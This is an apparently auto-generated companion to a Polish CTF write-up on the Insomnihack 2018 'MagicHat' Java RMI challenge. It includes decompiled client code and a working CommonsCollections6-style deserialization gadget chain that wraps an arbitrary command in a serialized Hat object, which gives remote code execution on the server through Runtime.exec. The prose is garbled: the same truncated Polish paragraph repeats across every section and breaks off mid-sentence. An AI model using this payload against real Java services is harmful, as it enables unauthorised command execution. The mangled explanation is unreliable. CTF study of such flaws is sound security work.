# MagicHat (Pwn, 321p, 9 solved)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E917D5A5114E0835`
> Repository: p4-team/ctf
> Original path: 2018-01-20-insomnihack/pwn_magic_hat/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-01-20-insomnihack/pwn_magic_hat/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2018 01 20 Insomnihack
**Difficulty:** 

## Description

W zadaniu dostajemy klienta dla aplikacji Java RMI. Możemy dodać ten jar jako bibliotekę w IntelliJ IDEA żeby automatycznie zobaczyć zdekompilowany kod. Kod jest dość prosty, łączymy się z serwerem za pomocą RMI, następnie możemy dodać pewne obiekty do obiektu Hat a potem wysłać je do serwera. Serwer bierze te obiekty i wykonuje na nich pewne operacje. RMI pozwala na przekazywanie pomiędzy zdalnymi klientami 2 typów obiektów - obiekty Remote (przesyłane jako proxy) oraz obiekty Serializable, w formie zserializowanej. W naszym przypadku wszystkie artefakty które możemy umieścić w Hat są Serializable. Klasa Hat to po prostu: Podatność w tym zadaniu polega na tym, że serwer musi zdeserializować

## Concept

W zadaniu dostajemy klienta dla aplikacji Java RMI. Możemy dodać ten jar jako bibliotekę w IntelliJ IDEA żeby automatycznie zobaczyć zdekompilowany kod. Kod jest dość prosty, łączymy się z serwerem za pomocą RMI, następnie możemy dodać pewne obiekty do obiektu Hat a potem wysłać je do serwera. Serwer bierze te obiekty i wykonuje na nich pewne operacje. RMI pozwala na przekazywanie pomiędzy zdalnymi klientami 2 typów obiektów - obiekty Remote (przesyłane jako proxy) oraz obiekty Serializable, w formie zserializowanej. W naszym przypadku wszystkie artefakty które możemy umieścić w Hat są Serializable. Klasa Hat to po prostu: Podatność w tym zadaniu polega na tym, że serwer musi zdeserializować

## Objective

Reproduce the documented solution for MagicHat (Pwn, 321p, 9 solved) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- PL version
- PL version (command 2)
- PL version (command 3)

## Tools

curl, file

## Phases

### analysis: PL version

W zadaniu dostajemy klienta dla aplikacji Java RMI. Możemy dodać ten jar jako bibliotekę w IntelliJ IDEA żeby automatycznie zobaczyć zdekompilowany kod. Kod jest dość prosty, łączymy się z serwerem za pomocą RMI, następnie możemy dodać pewne obiekty do obiektu Hat a potem wysłać je do serwera. Serwer bierze te obiekty i wykonuje na nich pewne operacje. RMI pozwala na przekazywanie pomiędzy zdalnymi klientami 2 typów obiektów - obiekty Remote (przesyłane jako proxy) oraz obiekty Serializable, w f

```java
Properties props = System.getProperties();
props.setProperty("javax.net.ssl.trustStore", "magic_hat_truststore");
props.setProperty("javax.net.ssl.trustStorePassword", "magic_hat");
Registry registry = LocateRegistry.getRegistry(InetAddress.getByName("magichat.teaser.insomnihack.ch").getHostName(), 51966, new SslRMIClientSocketFactory());
WizardAPI wizardAPI = (WizardAPI)registry.lookup("Wizard");
//
Hat magicHat = wizardAPI.getMagicHat();
//
magicHat.add(new Wand());
//
Pair answer = wizardAPI.castASpell(magicHat);
magicHat = (Hat)answer.getRight();
System.out.println((String)answer.getLeft());
```

### analysis: PL version (command 2)

W zadaniu dostajemy klienta dla aplikacji Java RMI. Możemy dodać ten jar jako bibliotekę w IntelliJ IDEA żeby automatycznie zobaczyć zdekompilowany kod. Kod jest dość prosty, łączymy się z serwerem za pomocą RMI, następnie możemy dodać pewne obiekty do obiektu Hat a potem wysłać je do serwera. Serwer bierze te obiekty i wykonuje na nich pewne operacje. RMI pozwala na przekazywanie pomiędzy zdalnymi klientami 2 typów obiektów - obiekty Remote (przesyłane jako proxy) oraz obiekty Serializable, w f

```java
public class Hat extends Artifact {
    private Bag content = new HashBag();

    public void add(Artifact a) {
        this.content.add(a);
    }

    public String toString() {
        String str = super.toString();
        if (!this.content.isEmpty()) {
            str = str + " that contains: \n" + this.content.toString().replace(":", "x ").replace(',', '\n');
        }
        return str;
    }
}
```

### analysis: PL version (command 3)

W zadaniu dostajemy klienta dla aplikacji Java RMI. Możemy dodać ten jar jako bibliotekę w IntelliJ IDEA żeby automatycznie zobaczyć zdekompilowany kod. Kod jest dość prosty, łączymy się z serwerem za pomocą RMI, następnie możemy dodać pewne obiekty do obiektu Hat a potem wysłać je do serwera. Serwer bierze te obiekty i wykonuje na nich pewne operacje. RMI pozwala na przekazywanie pomiędzy zdalnymi klientami 2 typów obiektów - obiekty Remote (przesyłane jako proxy) oraz obiekty Serializable, w f

```java
private static Hat preparePayload(String command) {
	// like in CommonsCollections6
	String[] execArgs = new String[]{command};
	Transformer[] transformers = new Transformer[]{new ConstantTransformer(Runtime.class), new InvokerTransformer("getMethod", new Class[]{String.class, Class[].class}, new Object[]{"getRuntime", new Class[0]}), new InvokerTransformer("invoke", new Class[]{Object.class, Object[].class}, new Object[]{null, new Object[0]}), new InvokerTransformer("exec", new Class[]{String.class}, execArgs), new ConstantTransformer(1)};
	Transformer transformerChain = new ChainedTransformer(transformers);
	Map innerMap = new HashMap();
	Map lazyMap = LazyMap.decorate(innerMap, transformerChain);
	TiedMapEntry entry = new TiedMapEntry(lazyMap, "foo");
	HashBag bagWithExploit = new HashBag();
	bagWithExploit.add(new Object());

	Map internalMap = Whitebox.getInternalState(bagWithExploit, "map");
	Object[] nodesArray = Whitebox.getInternalState(internalMap, "table");
	Object node = Arrays.stream(nodesArray)
			.filter(Objects::nonNull)
			.findFirst()
			.orElseThrow(() -> new RuntimeException("this can't happen"));
	Whitebox.setInternalState(node, "key", entry);

	Hat hat = new Hat();
	Whitebox.setInternalState(hat, "content", bagWithExploit);
	return hat;
}
```

## Source

- Repository: `p4-team/ctf`
- Path: `2018-01-20-insomnihack/pwn_magic_hat/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-01-20-insomnihack/pwn_magic_hat/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
